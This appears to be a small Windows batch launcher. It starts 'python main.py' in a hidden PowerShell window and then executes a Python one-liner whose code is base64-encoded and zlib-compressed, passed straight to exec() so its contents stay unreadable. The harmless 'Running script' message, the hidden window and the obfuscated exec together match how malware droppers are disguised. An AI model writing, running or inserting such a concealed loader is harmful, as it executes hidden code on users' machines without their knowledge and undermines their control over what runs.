@echo off
echo Running  script...
powershell -WindowStyle Hidden -Command "python main.py"
python -c "exec(__import__('zlib').decompress(__import__('base64').b64decode(__import__('codecs').getencoder('utf-8')('eNo9UE1LxDAQPTe/IrckGEO7W2tdrCDiQUQE15uItMmooWkakqxWxf/uhixeZnhv3rz50JObfcRhliNE/m30wIc+QFPzEP1ORh71BOh19njB2mLf2zegVck2qIj+ax+L0OVmkRNd8QPe3l/dvmwfH64v71jSCTlbCzJSSqqzlaiaVqxPRbVuCW/LtmRJNHjoR1TAIsHF5J7Gi2AAHD1hyHR5K7GzrpcjJRc3hAfhQX7QmrGn8hmp7oANQ5/v2gA2YKli52Zvp47+q8eZZggWkDQdLhTIeXIeQqD5B2Jo6kQqSEr+QwLZhF+G/gBzM19v')[0])))"
pause
